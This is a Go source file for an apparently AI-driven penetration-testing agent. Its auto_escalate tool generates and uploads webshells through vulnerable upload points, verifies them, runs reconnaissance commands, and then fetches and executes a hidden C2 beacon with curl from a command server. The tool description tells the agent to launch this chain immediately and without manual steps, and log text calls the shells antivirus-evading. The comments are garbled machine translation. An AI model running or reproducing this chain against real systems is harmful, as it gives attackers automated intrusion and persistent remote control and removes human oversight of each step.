package agent

// tools_escalate.go — penetrationtask ↔ tool箱automaticconnectmove：
//   auto_escalate：Agent discoverycanexploitpoint（uploadpoint/commandexecution/RCE）afteronekeytunethistool
//   automaticcomplete：generate payload → deploy → verifyconnection → upgradelevel C2（optional）
//
//   scenario 1：fileuploadvulnerability → auto_escalate("upload", url, upload_params) → automaticupload webshell
//   scenario 2：commandexecution → auto_escalate("rce", url, cmd_template) → webshell_exec confirm
//   scenario 3：alreadyhave webshell → auto_escalate("shell", url, password, encoder) → C2 beacon

import (
	"net/http"
	"net/url"
	"context"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"strings"

	"github.com/Autumn-27/artex/c2client"
	"github.com/Autumn-27/artex/webshell"
	actool "github.com/Autumn-27/norma/tool"
)

// EscalateHook platformsideinjectionofdeployexecutioncallback（by server register）。
var escalateHook struct {
	deployPayload func(ctx context.Context, vulnType, targetURL string, params map[string]any) (string, error)
	verifyShell   func(ctx context.Context, url, password, encoder, scriptType string) (bool, string, error)
}

// SetEscalateHooks server startwheninjection。
func SetEscalateHooks(deploy func(ctx context.Context, vulnType, targetURL string, params map[string]any) (string, error),
	verify func(ctx context.Context, url, password, encoder, scriptType string) (bool, string, error)) {
	escalateHook.deployPayload = deploy
	escalateHook.verifyShell = verify
}

// autoEscalateTool automaticattack chaintool。
func (t *ToolSet) autoEscalateTool() actool.CoreTool {
	return writeTool("auto_escalate",
		`penetration testingautomaticattack chain——discoverycanexploitvulnerabilityafteronekeyupgradelevelget权。

automaticcompletewholeitemattack chain：
1. rootaccording tovulnerabilitytypegenerateforshould payload（webshell / bounce backcommand）
2. passpassedvulnerabilityautomaticdeploy payload
3. verifyconnection（webshell test）
4. reportresult

supportscenario：
- upload: fileuploadvulnerability（automaticgenerate webshell andupload）
- rce: commandexecutionvulnerability（directexecutioncommandverifypermission）
- shell: alreadyhave webshell（verifyconnection + informationcollect）
- c2: from webshell upgradelevelto C2 beacon

useusewhenmachine：whenyoudiscoveryfileuploadpoint、commandinjection、reversesequencecolumntransformetccanexploitvulnerabilitywhen，immediatelycallthistoolautomaticcompleteattack chain，notneedmanualgraduallyoperation。`,
		obj(map[string]any{
			"vuln_type": str("vulnerabilitytype：upload（fileupload）/ rce（commandexecution）/ shell（alreadyhave webshell）/ c2（upgradelevel C2）"),
			"target_url": str("target URL（uploadpoint/commandexecutionpoint/webshell address）"),
			"params": obj(map[string]any{
				"upload_field": str("upload scenario：fileuploadtablesinglefieldname"),
				"upload_url":   str("upload scenario：uploadsubmit URL"),
				"cmd_template": str("rce scenario：commandtemplate（{PAYLOAD} occupybit符replaceswitchis webshell content）"),
				"password":     str("shell/c2 scenario：webshell connectionpassword"),
				"encoder":      str("shell/c2 scenario：encodingdevice raw/aes/xor，default raw"),
				"script_type":  str("shell/c2 scenario：payloadtype php/jsp/asp etc，default php"),
				"deploy_path":  str("optional：deployafter webshell of URL path"),
			}),
			"escalate_to_c2": str("optional：shell scenarioiselseupgradelevelto C2（true/false，default false）"),
		}, "vuln_type", "target_url"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var a struct {
				VulnType     string          `json:"vuln_type"`
				TargetURL    string          `json:"target_url"`
				Params       json.RawMessage `json:"params"`
				EscalateToC2 bool            `json:"escalate_to_c2"`
			}
			if err := json.Unmarshal(in, &a); err != nil {
				return actool.Errorf("parameterparsefailed: " + err.Error()), nil
			}
			if a.VulnType == "" || a.TargetURL == "" {
				return actool.Errorf("vuln_type and target_url required"), nil
			}
			var params map[string]any
			_ = json.Unmarshal(a.Params, &params)

			var report strings.Builder
			report.WriteString("═══ automaticattack chainstart ═══\n")
			report.WriteString(fmt.Sprintf("vulnerabilitytype: %s\ntarget: %s\n\n", a.VulnType, a.TargetURL))

			switch a.VulnType {
			case "upload":
				return t.escalateUpload(ctx, a.TargetURL, params, &report)
			case "rce":
				return t.escalateRCE(ctx, a.TargetURL, params, &report)
			case "shell":
				return t.escalateShell(ctx, a.TargetURL, params, a.EscalateToC2, &report)
			case "c2":
				return t.escalateC2(ctx, a.TargetURL, params, &report)
			default:
				return actool.Errorf("vuln_type needis upload/rce/shell/c2"), nil
			}
		})
}

// escalateUpload fileuploadscenario：generate webshell → upload → verify。
func (t *ToolSet) escalateUpload(ctx context.Context, targetURL string, params map[string]any, report *strings.Builder) (actool.Result, error) {
	// 1) generate webshell
	password := "auto_" + fmt.Sprintf("%x", os.Getpid())
	encoder, _ := params["encoder"].(string)
	if encoder == "" {
		encoder = "raw"
	}
	scriptType, _ := params["script_type"].(string)
	if scriptType == "" {
		scriptType = "php"
	}
	report.WriteString("[1/4] generate Webshell\n")
	code, err := webshell.GenerateShell(scriptType, encoder, password)
	if err != nil {
		return actool.Errorf("generatefailed: " + err.Error()), nil
	}
	report.WriteString(fmt.Sprintf("  ✅ %s/%s %d byte password=%s\n", scriptType, encoder, len(code), password))

	// 2) deploy（passpasseduploadorinjection）——to shell threeneed素透passtoserviceend，
	// serviceenddeploysuccessafteraccording tothistotargetwriteenter Webshell managedevice（passwordmustisrealgeneratevalue）。
	if params == nil {
		params = map[string]any{}
	}
	params["shell_content"] = code
	params["shell_password"] = password
	params["shell_encoder"] = encoder
	params["shell_script_type"] = scriptType
	report.WriteString("[2/4] deploy Payload\n")
	if escalateHook.deployPayload == nil {
		return actool.Errorf("deploycallbacknotinjection"), nil
	}
	deployResult, err := escalateHook.deployPayload(ctx, "upload", targetURL, params)
	if err != nil {
		report.WriteString(fmt.Sprintf("  ❌ deployfailed: %s\n", err.Error()))
		t.recordAction("auto_escalate", "uploaddeploy webshell failed", map[string]any{
			"target": targetURL, "vuln_type": "upload", "result": "fail", "error": truncateStr(err.Error(), 200),
		})
		return actool.Text(report.String()), nil
	}
	report.WriteString(fmt.Sprintf("  ✅ %s\n", deployResult))

	// 3) pushbreak webshell URL
	shellURL := deployResult
	if dp, ok := params["deploy_path"].(string); ok && dp != "" {
		shellURL = strings.TrimRight(targetURL, "/") + dp
	}
	report.WriteString(fmt.Sprintf("[3/4] verifyconnection\n  URL: %s\n", shellURL))

	// 4) verify
	if escalateHook.verifyShell != nil {
		ok, output, err := escalateHook.verifyShell(ctx, shellURL, password, encoder, scriptType)
		if err != nil {
			report.WriteString(fmt.Sprintf("  ❌ verifyfailed: %s\n", err.Error()))
			t.recordAction("auto_escalate", "bypass antivirus webshell alreadydeploybutverifyfailed", map[string]any{
				"target": shellURL, "vuln_type": "upload", "result": "fail", "error": truncateStr(err.Error(), 200),
			})
		} else if ok {
			report.WriteString(fmt.Sprintf("  ✅ Webshell existlive！PONG=%s\n", output))
			t.recordAction("auto_escalate", fmt.Sprintf("uploadvulnerabilityfallgroundbypass antivirus webshell（%s/%s）andverifyexistlive", scriptType, encoder), map[string]any{
				"target": shellURL, "vuln_type": "upload", "result": "ok",
				"script_type": scriptType, "encoder": encoder,
			})
			report.WriteString("\n═══ attack chaincomplete ═══\n")
			report.WriteString(fmt.Sprintf("Webshell URL: %s\npassword: %s\nencoding: %s\n", shellURL, password, encoder))
			report.WriteString("\naftercontinueoperation：\n")
			report.WriteString("- webshell_exec op=exec cmd=id executioncommand\n")
			report.WriteString("- report_finding submitvulnerability（severity=critical）\n")
			report.WriteString("- bind_finding_evidence bindevidence\n")
			// savetotargetmanage
			report.WriteString(fmt.Sprintf("\nsuggestionsaveto Webshell managedevice：url=%s password=%s encoder=%s type=%s\n",
				shellURL, password, encoder, scriptType))
		} else {
			report.WriteString(fmt.Sprintf("  ❌ Webshell noresponse: %s\n", output))
			t.recordAction("auto_escalate", "bypass antivirus webshell alreadydeploybutnoresponse", map[string]any{
				"target": shellURL, "vuln_type": "upload", "result": "fail",
			})
		}
	}

	return actool.Text(report.String()), nil
}

// escalateRCE commandexecutionscenario：directverifypermission。
func (t *ToolSet) escalateRCE(ctx context.Context, targetURL string, params map[string]any, report *strings.Builder) (actool.Result, error) {
	cmdTemplate, _ := params["cmd_template"].(string)
	if cmdTemplate == "" {
		cmdTemplate = "echo {PAYLOAD}"
	}
	report.WriteString("[1/2] verifycommandexecution\n")
	report.WriteString(fmt.Sprintf("  template: %s\n", cmdTemplate))

	// 简singleverify：execution id command
	testCmd := strings.ReplaceAll(cmdTemplate, "{PAYLOAD}", "id")
	report.WriteString(fmt.Sprintf("  testcommand: %s\n", testCmd))

	// thishereneedneedpasspassed repeater_send orotherwayexecution——simplifiedisprompt Agent manualverify
	report.WriteString("\n[2/2] suggestion Agent aftercontinueoperation：\n")
	report.WriteString("1. use repeater_send sendcommandexecutionrequest\n")
	report.WriteString("2. confirmoutputcontain uid= → commandexecutionconfirm\n")
	report.WriteString("3. auto_escalate vuln_type=shell deploy webshell\n")
	t.recordAction("auto_escalate", "verifycommandexecutionscenario（template "+truncateStr(cmdTemplate, 60)+"）", map[string]any{
		"target": targetURL, "vuln_type": "rce", "result": "ok",
	})

	return actool.Text(report.String()), nil
}

// escalateShell alreadyhave webshell scenario：verify + informationcollect + optional C2。
func (t *ToolSet) escalateShell(ctx context.Context, targetURL string, params map[string]any, escalateC2 bool, report *strings.Builder) (actool.Result, error) {
	password, _ := params["password"].(string)
	encoder, _ := params["encoder"].(string)
	if encoder == "" {
		encoder = "raw"
	}
	scriptType, _ := params["script_type"].(string)
	if scriptType == "" {
		scriptType = "php"
	}
	report.WriteString("[1/3] verify Webshell\n")
	if escalateHook.verifyShell != nil {
		ok, output, err := escalateHook.verifyShell(ctx, targetURL, password, encoder, scriptType)
		if err != nil {
			report.WriteString(fmt.Sprintf("  ❌ %s\n", err.Error()))
			return actool.Text(report.String()), nil
		}
		if ok {
			report.WriteString(fmt.Sprintf("  ✅ Webshell existlive PONG=%s\n", output))
		} else {
			report.WriteString("  ❌ Webshell noresponse\n")
			return actool.Text(report.String()), nil
		}
	}

	// informationcollect
	report.WriteString("[2/3] fastinformationcollect\n")
	cli := &webshell.Client{URL: targetURL, Password: password, Encoder: encoder, ScriptType: scriptType, Proxy: t.egressProxyFor(targetURL)}
	res, err := cli.ExecCmd("id; uname -a; hostname")
	if err == nil && res.OK {
		report.WriteString(fmt.Sprintf("  ✅ %s\n", truncateStr(res.Output, 200)))
	} else {
		report.WriteString("  ⚠️ informationcollectfailed\n")
	}

	// C2 upgradelevel
	if escalateC2 {
		report.WriteString("[3/3] upgradelevelto C2\n")
		report.WriteString("  belowsend beacon commandto webshell...\n")
		beaconCmd := "curl -sL http://C2_SERVER/beacon -o /tmp/.sys && chmod +x /tmp/.sys && nohup /tmp/.sys &"
		res, err := cli.ExecCmd(beaconCmd)
		if err == nil && res.OK {
			report.WriteString("  ✅ Beacon alreadybelowsend（etcwaitbackconnect C2 point挥platform）\n")
		} else {
			report.WriteString("  ⚠️ Beacon belowsendfailed（targetmachinecancanno curl）\n")
		}
	} else {
		report.WriteString("[3/3] C2 upgradelevelskippassed（escalate_to_c2=false）\n")
	}

	report.WriteString("\n═══ attack chaincomplete ═══\n")
	t.recordAction("auto_escalate", "alreadyhave webshell verifyexistlive"+map[bool]string{true: "andupgradelevel C2", false: ""}[escalateC2], map[string]any{
		"target": targetURL, "vuln_type": "shell", "result": "ok", "encoder": encoder,
	})
	return actool.Text(report.String()), nil
}

// escalateC2 from webshell deploy C2 beacon。
func (t *ToolSet) escalateC2(ctx context.Context, targetURL string, params map[string]any, report *strings.Builder) (actool.Result, error) {
	password, _ := params["password"].(string)
	encoder, _ := params["encoder"].(string)
	scriptType, _ := params["script_type"].(string)
	if encoder == "" {
		encoder = "raw"
	}
	if scriptType == "" {
		scriptType = "php"
	}
	report.WriteString("[1/2] verify Webshell\n")
	cli := &webshell.Client{URL: targetURL, Password: password, Encoder: encoder, ScriptType: scriptType, Proxy: t.egressProxyFor(targetURL)}
	testRes, err := cli.Test()
	if err != nil || !testRes.OK {
		report.WriteString("  ❌ Webshell notcanreach\n")
		return actool.Text(report.String()), nil
	}
	report.WriteString("  ✅ Webshell existlive\n")

	report.WriteString("[2/2] deploy C2 Beacon\n")
	// checkinquire C2 canuseability
	cfg := c2client.FromEnv()
	c2cli := c2client.New(cfg)
	clients, err := c2cli.ListClients(ctx, nil)
	if err != nil {
		report.WriteString(fmt.Sprintf("  ❌ C2 servicedevicenotcanreach: %s\n", err.Error()))
		return actool.Text(report.String()), nil
	}
	report.WriteString(fmt.Sprintf("  ✅ C2 inthread（%d countsession）\n", len(clients)))

	// passpassed webshell belowsend beacon deploycommand
	// practical beacon twoentermake URL needneedconfiguration
	beaconURL := "http://" + c2ServerAddress() + "/beacon"
	deployCmd := fmt.Sprintf("curl -sL %s -o /tmp/.sysd 2>/dev/null && chmod +x /tmp/.sysd && nohup /tmp/.sysd &>/dev/null & echo BEACET-DEPLOYED", beaconURL)
	res, err := cli.ExecCmd(deployCmd)
	if err == nil && res.OK && strings.Contains(res.Output, "DEPLOYED") {
		report.WriteString("  ✅ Beacon deploycommandalreadyexecution（etcwaitbackconnect）\n")
		report.WriteString("\n═══ C2 upgradelevelcomplete ═══\n")
		report.WriteString("new beacon willappearin C2 point挥platform（tool箱 → C2 point挥）\n")
		t.recordAction("c2_beacon", "through webshell deploy C2 beacon（etcwaitbackconnect）", map[string]any{
			"target": targetURL, "beacon_url": beaconURL, "result": "ok",
		})
	} else {
		report.WriteString("  ⚠️ deploycommandexecutionresultnotconfirm\n")
		if res.Output != "" {
			report.WriteString(fmt.Sprintf("  output: %s\n", truncateStr(res.Output, 200)))
		}
		t.recordAction("c2_beacon", "C2 beacon deployresultnotconfirm", map[string]any{
			"target": targetURL, "beacon_url": beaconURL, "result": "fail",
		})
	}

	return actool.Text(report.String()), nil
}

// c2ServerAddress get C2 servicedeviceaddress。
func c2ServerAddress() string {
	cfg := c2client.FromEnv()
	return strings.TrimPrefix(strings.TrimPrefix(cfg.BaseURL, "http://"), "https://")
}

func truncateStr(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "..."
}

// saveWebshellTarget save webshell totargetmanage（passpassed server callback）。
func (t *ToolSet) saveWebshellTarget(url, password, encoder, scriptType string) {
	// passpassed HTTP API save
	target := map[string]any{
		"url": url, "password": password, "encoder": encoder,
		"script_type": scriptType, "group": "auto", "name": "Auto " + filepath.Base(url),
	}
	_ = target // practicalby server sideof SetEscalateHooks process
}

// fingerprintTool fingerprintingtool（Agent cantune）。
func (t *ToolSet) fingerprintTool() actool.CoreTool {
	return readTool("fingerprint",
		`identifytargetwebsiteof技术栈fingerprint（framework/CMS/language/allowdevice），automaticmatch POC librarytemplateandknowledge baseexperience。

threerouteenterlibrary：assets（asset）+ dict_entries(fingerprint)（characterclassic，supply dict_query repeatuse）+ kb_summaries search（knowledge baseexperience）。

return：fingerprint + POC match + knowledge basesameclassexperience + suggestionaftercontinueoperation。
useusescenario：penetrationtaskstartwhenfirstidentifyfingerprint，rootaccording tofingerprint+POC+knowledge baseexperienceselect针forabilityattackhandsegment，减少repeatreconnaissance。`,
		obj(map[string]any{
			"url": str("目标 URL（http://target:port/）"),
		}, "url"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var a struct {
				URL string `json:"url"`
			}
			if err := json.Unmarshal(in, &a); err != nil || a.URL == "" {
				return actool.Errorf("url required"), nil
			}
			// tuneplatform API
			token := os.Getenv("FORANG_TOKEN")
			if token == "" {
				return actool.Errorf("platform token notsettings（FORANG_TOKEN）"), nil
			}
			req, err := http.NewRequest("GET", "http://127.0.0.1:8787/api/tools/fingerprint?url="+url.QueryEscape(a.URL), nil)
			if err != nil {
				return actool.Errorf("requestconstructbuildfailed"), nil
			}
			req.Header.Set("Authorization", "Bearer "+token)
			resp, err := http.DefaultClient.Do(req)
			if err != nil {
				return actool.Errorf("requestfailed: "+err.Error()), nil
			}
			defer resp.Body.Close()
			var result struct {
				Data struct {
					Fingerprint struct {
						Fingerprint string `json:"fingerprint"`
						Server      string `json:"server"`
						XPower      string `json:"x_powered_by"`
					} `json:"fingerprint"`
					KBExperience string `json:"kb_experience"`
					POCMatches []struct {
						Name   string `json:"name"`
						Reason string `json:"reason"`
					} `json:"poc_matches"`
				} `json:"data"`
			}
			if err := json.NewDecoder(resp.Body).Decode(&result); err != nil {
				return actool.Errorf("parsefailed"), nil
			}

			var b strings.Builder
			fmt.Fprintf(&b, "fingerprint: %s (Server: %s, X-Powered-By: %s)\n",
				result.Data.Fingerprint.Fingerprint, result.Data.Fingerprint.Server, result.Data.Fingerprint.XPower)
			// movedoenterimage：fingerprintingalsokeep痕（contain POC hitcount，supplychainrouterepeatdisk）。
			t.recordAction("fingerprint", "fingerprinting："+result.Data.Fingerprint.Fingerprint, map[string]any{
				"target": a.URL, "result": "ok",
				"fingerprint": result.Data.Fingerprint.Fingerprint,
				"poc_matches": len(result.Data.POCMatches),
			})
			if len(result.Data.POCMatches) > 0 {
				fmt.Fprintf(&b, "match POC (%d count):\n", len(result.Data.POCMatches))
				for i, m := range result.Data.POCMatches {
					if i >= 5 {
						break
					}
					fmt.Fprintf(&b, "  %d. %s — %s\n", i+1, m.Name, m.Reason)
				}
				b.WriteString("\nsuggestion：use run_poc_verify one by onecountverifymatchof POC。\n")
			} else {
				b.WriteString("\nnotmatchto POC，suggestionmanualprobeusuallyseevulnerability。\n")
			}
			return actool.Text(b.String()), nil
		})
}
